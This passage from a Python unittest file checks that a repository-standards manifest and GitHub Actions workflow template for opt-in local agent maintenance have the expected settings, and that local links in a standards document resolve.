        entry = entries[0]
        self.assertEqual(entry["profiles"], [])
        self.assertEqual(entry["strategy"], "opt_in_reusable_local_agent_maintenance")

        strategies = [item["strategy"] for item in manifest["files"]]
        self.assertEqual(
            strategies.count("opt_in_reusable_local_agent_maintenance"),
            1,
            "Opt-in local agent maintenance strategy must be unique",
        )

        meta = manifest["local_agentic_maintenance"]
        self.assertEqual(meta["enrollment"], "opt_in")
        self.assertEqual(meta["default_tier"], "accurate")
        self.assertEqual(meta["tiers"]["accurate"]["max_steps"], 6)
        self.assertEqual(meta["tiers"]["fast"]["max_steps"], 12)
        self.assertEqual(meta["max_cache_bytes"], 8000000000)

        template = _load_yaml(TEMPLATE_PATH)
        self.assertEqual(template["permissions"], {})
        self.assertEqual(
            template["jobs"]["maintain"]["uses"],
            "edithatogo/repository-standards/.github/workflows/local-agent-maintenance.yml@<REVIEWED_STANDARDS_COMMIT_SHA>",
        )
        self.assertEqual(
            template["jobs"]["maintain"]["secrets"],
            {"LOCAL_AGENT_PR_APP_PRIVATE_KEY": "${{ secrets.LOCAL_AGENT_PR_APP_PRIVATE_KEY }}"},
        )

    def test_standard_doc_local_links_exist(self) -> None:
        text = STANDARD_DOC_PATH.read_text(encoding="utf-8")
        links = re.findall(r"\[[^\]]+\]\(([^)#]+)\)", text)
        self.assertGreater(len(links), 0)
        for target in links:
            if target.startswith(("http://", "https://", "mailto:")):
                continue
            resolved = (STANDARD_DOC_PATH.parent / target).resolve()
            self.assertTrue(resolved.exists(), f"Broken local link in standard doc: {target}")


if __name__ == "__main__":
    unittest.main()
